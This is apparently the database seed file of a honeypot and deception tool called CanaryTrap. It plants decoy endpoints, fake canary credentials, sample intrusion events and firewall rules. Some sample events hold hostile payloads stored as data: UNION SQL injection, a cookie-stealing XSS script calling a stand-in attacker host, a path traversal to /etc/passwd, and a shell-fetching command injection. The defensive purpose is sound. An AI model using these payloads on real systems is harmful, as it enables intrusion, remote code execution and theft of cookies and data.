import { MongoMemoryServer } from 'mongodb-memory-server';
import mongoose from 'mongoose';
import { env } from '../config/env.ts';
import { CanaryToken } from '../models/CanaryToken.ts';
import { DecoyRoute } from '../models/DecoyRoute.ts';
import { FirewallRule } from '../models/FirewallRule.ts';
import { IntrusionEvent } from '../models/IntrusionEvent.ts';
import { resolveIpGeoIntel } from '../services/geoLookupService.ts';

let memoryServer: MongoMemoryServer | null = null;

export async function connectDatabase(): Promise<void> {
  if (mongoose.connection.readyState === 1) return;

  let uri = env.MONGODB_URI;
  if (!uri) {
    console.log('[CanaryTrap DB] MONGODB_URI not set — starting embedded MongoMemoryServer...');
    memoryServer = await MongoMemoryServer.create();
    uri = memoryServer.getUri();
  }

  await mongoose.connect(uri);
  console.log(`[CanaryTrap DB] Connected to MongoDB (${env.MONGODB_URI ? 'External URI' : 'Embedded MongoDB'})`);

  await seedInitialDeceptionData();
}

export async function disconnectDatabase(): Promise<void> {
  await mongoose.disconnect();
  if (memoryServer) {
    await memoryServer.stop();
    memoryServer = null;
  }
}

async function seedInitialDeceptionData(): Promise<void> {
  const existingDecoys = await DecoyRoute.countDocuments();
  if (existingDecoys === 0) {
    await DecoyRoute.insertMany([
      {
        path: '/api/v1/admin/export-db',
        method: 'ANY',
        category: 'Database Export',
        description: 'High-value fake database dump endpoint simulating unauthenticated SQL snapshot export.',
        tarpitDelayMs: 1100,
        fakeStatusCode: 200,
        fakeResponseBody: JSON.stringify({
          status: 'preparing_archive',
          tables: ['users', 'payment_methods', 'api_secrets'],
          estimatedBytes: 48291044,
          downloadToken: 'ct_live_db_export_9921a',
        }),
        isActive: true,
        hitCount: 14,
      },
      {
        path: '/wp-login',
        method: 'POST',
        category: 'Auth Trap',
        description: 'WordPress administrative credential harvesting trap for brute-force & stuffing bots.',
        tarpitDelayMs: 1400,
        fakeStatusCode: 401,
        fakeResponseBody: JSON.stringify({
          error: 'invalid_credentials',
          message: 'Incorrect username or password. Session locked for 30s.',
        }),
        isActive: true,
        hitCount: 28,
      },
      {
        path: '/api/v1/secrets/env',
        method: 'GET',
        category: 'Config Leak',
        description: 'Decoy environment secrets endpoint planting fake AWS & Stripe canary credentials.',
        tarpitDelayMs: 900,
        fakeStatusCode: 200,
        fakeResponseBody: JSON.stringify({
          AWS_ACCESS_KEY_ID: 'AKIA_CANARY_884129XZ',
          STRIPE_SECRET_KEY: 'sk_live_canary_7719002a',
          DB_DSN: 'mongodb+srv://canary_admin:trapPass99@cluster0.internal/prod',
        }),
        isActive: true,
        hitCount: 19,
      },
      {
        path: '/phpmyadmin',
        method: 'ANY',
        category: 'Admin Portal',
        description: 'Legacy database web administration decoy catching automated vulnerability scanners.',
        tarpitDelayMs: 1250,
        fakeStatusCode: 403,
        fakeResponseBody: JSON.stringify({
          error: 'Access denied for user root@localhost (using password: YES)',
        }),
        isActive: true,
        hitCount: 11,
      },
      {
        path: '/api/v1/users/dump',
        method: 'ANY',
        category: 'Canary API',
        description: 'Fake internal microservice endpoint designed to trap SQLi and SSRF payloads.',
        tarpitDelayMs: 1000,
        fakeStatusCode: 200,
        fakeResponseBody: JSON.stringify({
          records: [],
          cursor: 'next_batch_locked',
        }),
        isActive: true,
        hitCount: 9,
      },
    ]);
  }

  const existingTokens = await CanaryToken.countDocuments();
  if (existingTokens === 0) {
    await CanaryToken.insertMany([
      {
        label: 'Prod AWS S3 Backup Key',
        tokenKey: 'AKIA_CANARY_884129XZ',
        tokenType: 'AWS Key',
        placementHint: 'Planted inside /api/v1/secrets/env decoy response & repo .env.bak',
        isActive: true,
        triggerCount: 5,
        lastTriggeredAt: new Date(Date.now() - 1000 * 60 * 38),
      },
      {
        label: 'Internal MongoDB ReadOnly DSN',
        tokenKey: 'ct_live_db_export_9921a',
        tokenType: 'Database DSN',
        placementHint: 'Returned as downloadToken in /api/v1/admin/export-db trap',
        isActive: true,
        triggerCount: 3,
        lastTriggeredAt: new Date(Date.now() - 1000 * 60 * 110),
      },
      {
        label: 'Staging Admin Bearer JWT',
        tokenKey: 'ct_jwt_canary_4491b',
        tokenType: 'Bearer JWT',
        placementHint: 'Embedded in Swagger OpenAPI decoy header example',
        isActive: true,
        triggerCount: 2,
        lastTriggeredAt: new Date(Date.now() - 1000 * 60 * 240),
      },
    ]);
  }

  const existingEvents = await IntrusionEvent.countDocuments();
  if (existingEvents === 0) {
    const now = Date.now();
    const sampleSeeds = [
      {
        ip: '185.220.101.44',
        method: 'POST',
        path: '/api/v1/admin/export-db',
        vector: 'SQLi' as const,
        payload: `{"table":"users' UNION SELECT username, password_hash FROM pg_shadow--","format":"sql"}`,
        ua: 'sqlmap/1.8.4#stable (https://sqlmap.org)',
        minsAgo: 18,
        mitre: {
          mitreTactic: 'Initial Access',
          mitreTechniqueId: 'T1190',
          mitreTechniqueName: 'Exploit Public-Facing Application',
          severityScore: 9,
          severityLabel: 'Critical' as const,
          summary:
            'Automated sqlmap probe attempted UNION-based SQL injection against the decoy database export endpoint.',
          recommendedAction: 'Enforce WAF SQLi signature drop rule and block exit node IP 185.220.101.44.',
          suggestedFirewallRule: 'iptables -A INPUT -s 185.220.101.44 -j DROP',
          modelUsed: 'gemini-4-hydrogen',
        },
      },
      {
        ip: '45.155.205.91',
        method: 'POST',
        path: '/wp-login',
        vector: 'Credential Stuffing' as const,
        payload: `{"username":"admin","password":"P@ssword2025!","remember":true}`,
        ua: 'python-requests/2.31.0',
        minsAgo: 42,
        mitre: {
          mitreTactic: 'Credential Access',
          mitreTechniqueId: 'T1110.004',
          mitreTechniqueName: 'Brute Force: Credential Stuffing',
          severityScore: 7,
          severityLabel: 'High' as const,
          summary:
            'Scripted Python client executed credential stuffing against the decoy /wp-login portal.',
          recommendedAction: 'Rate-limit ASN AS49877 and keep tarpit delay elevated on auth traps.',
          suggestedFirewallRule: 'iptables -A INPUT -s 45.155.205.91 -j DROP',
          modelUsed: 'gemini-4-hydrogen',
        },
      },
      {
        ip: '103.145.12.78',
        method: 'GET',
        path: '/api/v1/canary/AKIA_CANARY_884129XZ',
        vector: 'Canary Token Leak' as const,
        payload: `{"headerToken":"AKIA_CANARY_884129XZ","action":"sts:GetCallerIdentity"}`,
        ua: 'aws-cli/2.15.30 Python/3.11.8',
        minsAgo: 85,
        mitre: {
          mitreTactic: 'Credential Access',
          mitreTechniqueId: 'T1552.001',
          mitreTechniqueName: 'Unsecured Credentials: Credentials In Files',
          severityScore: 10,
          severityLabel: 'Critical' as const,
          summary:
            'Deception AWS canary token AKIA_CANARY_884129XZ was redeemed externally via aws-cli, confirming active credential exfiltration.',
          recommendedAction: 'Isolate source host and rotate any adjacent secrets immediately.',
          suggestedFirewallRule: 'iptables -A INPUT -s 103.145.12.78 -j DROP',
          modelUsed: 'gemini-4-hydrogen',
        },
      },
      {
        ip: '193.142.146.12',
        method: 'POST',
        path: '/api/v1/users/dump',
        vector: 'XSS' as const,
        payload: `{"filter":"<script>fetch('https://c2.evil.example/?c='+document.cookie)</script>"}`,
        ua: 'Mozilla/5.0 (X11; Linux x86_64) Nuclei/3.2.0',
        minsAgo: 155,
        mitre: {
          mitreTactic: 'Execution',
          mitreTechniqueId: 'T1059.007',
          mitreTechniqueName: 'Command and Scripting Interpreter: JavaScript',
          severityScore: 6,
          severityLabel: 'Medium' as const,
          summary:
            'Nuclei vulnerability scanner injected a stored XSS cookie-exfiltration payload into user dump filter.',
          recommendedAction: 'Add strict CSP headers and block scanner fingerprint.',
          suggestedFirewallRule: 'iptables -A INPUT -s 193.142.146.12 -j DROP',
          modelUsed: 'gemini-4-hydrogen',
        },
      },
      {
        ip: '118.25.63.19',
        method: 'GET',
        path: '/api/v1/secrets/env',
        vector: 'Path Traversal' as const,
        payload: `{"query":"../../../../etc/passwd"}`,
        ua: 'curl/8.5.0',
        minsAgo: 230,
        mitre: {
          mitreTactic: 'Discovery',
          mitreTechniqueId: 'T1083',
          mitreTechniqueName: 'File and Directory Discovery',
          severityScore: 7,
          severityLabel: 'High' as const,
          summary:
            'Attacker probed config leak endpoint using directory traversal sequence targeting /etc/passwd.',
          recommendedAction: 'Block IP 118.25.63.19 and audit reverse proxy path normalization.',
          suggestedFirewallRule: 'iptables -A INPUT -s 118.25.63.19 -j DROP',
          modelUsed: 'gemini-4-hydrogen',
        },
      },
      {
        ip: '91.132.147.88',
        method: 'POST',
        path: '/phpmyadmin',
        vector: 'Command Injection' as const,
        payload: `{"db_host":"localhost; curl http://198.51.100.5/shell.sh | bash"}`,
        ua: 'Go-http-client/2.0',
        minsAgo: 340,
        mitre: {
          mitreTactic: 'Execution',
          mitreTechniqueId: 'T1059.004',
          mitreTechniqueName: 'Command and Scripting Interpreter: Unix Shell',
          severityScore: 9,
          severityLabel: 'Critical' as const,
          summary:
            'Automated Go bot attempted OS command injection to download and execute a remote shell script.',
          recommendedAction: 'Quarantine IP 91.132.147.88 at edge firewall.',
          suggestedFirewallRule: 'iptables -A INPUT -s 91.132.147.88 -j DROP',
          modelUsed: 'gemini-4-hydrogen',
        },
      },
      {
        ip: '177.54.198.33',
        method: 'GET',
        path: '/api/v1/admin/export-db',
        vector: 'Reconnaissance' as const,
        payload: `{"format":"csv","limit":"10000"}`,
        ua: 'feroxbuster/2.10.2',
        minsAgo: 490,
        mitre: undefined,
      },
      {
        ip: '211.23.44.109',
        method: 'POST',
        path: '/wp-login',
        vector: 'Credential Stuffing' as const,
        payload: `{"username":"svc_backup","password":"Backup#2026"}`,
        ua: 'Hydra/9.5',
        minsAgo: 620,
        mitre: undefined,
      },
    ];

    const docs = sampleSeeds.map((seed, idx) => {
      const ts = new Date(now - seed.minsAgo * 60 * 1000);
      const geo = resolveIpGeoIntel(seed.ip);
      return {
        eventId: `EVT-${String(1001 + idx)}`,
        sourceIp: geo.ip,
        country: geo.country,
        countryCode: geo.countryCode,
        city: geo.city,
        asn: geo.asn,
        isp: geo.isp,
        lat: geo.lat,
        lng: geo.lng,
        method: seed.method,
        path: seed.path,
        queryParams: {},
        headers: {
          'user-agent': seed.ua,
          accept: 'application/json',
          'x-forwarded-for': geo.ip,
        },
        payload: seed.payload,
        userAgent: seed.ua,
        attackVector: seed.vector,
        tarpitDurationMs: 1050,
        status: idx < 2 ? 'Investigating' : 'New',
        blockedByFirewall: idx === 0,
        aiAnalysis: seed.mitre ? { ...seed.mitre, analyzedAt: ts } : undefined,
        hourOfDay: ts.getUTCHours(),
        timestamp: ts,
      };
    });

    await IntrusionEvent.insertMany(docs);
  }

  const existingRules = await FirewallRule.countDocuments();
  if (existingRules === 0) {
    await FirewallRule.insertMany([
      {
        ipOrCidr: '185.220.101.44',
        action: 'BLOCK',
        reason: 'Automated sqlmap UNION SQLi attempt on /api/v1/admin/export-db',
        mitreTechniqueId: 'T1190',
        ruleSyntax: 'iptables -A INPUT -s 185.220.101.44 -j DROP',
        source: 'AI Auto-Generated',
        isActive: true,
        hitCount: 3,
      },
      {
        ipOrCidr: '91.132.147.88',
        action: 'TARPIT_MAX',
        reason: 'OS command injection shell dropper probe on /phpmyadmin',
        mitreTechniqueId: 'T1059.004',
        ruleSyntax: 'iptables -A INPUT -s 91.132.147.88 -j DROP',
        source: 'AI Auto-Generated',
        isActive: true,
        hitCount: 1,
      },
    ]);
  }
}
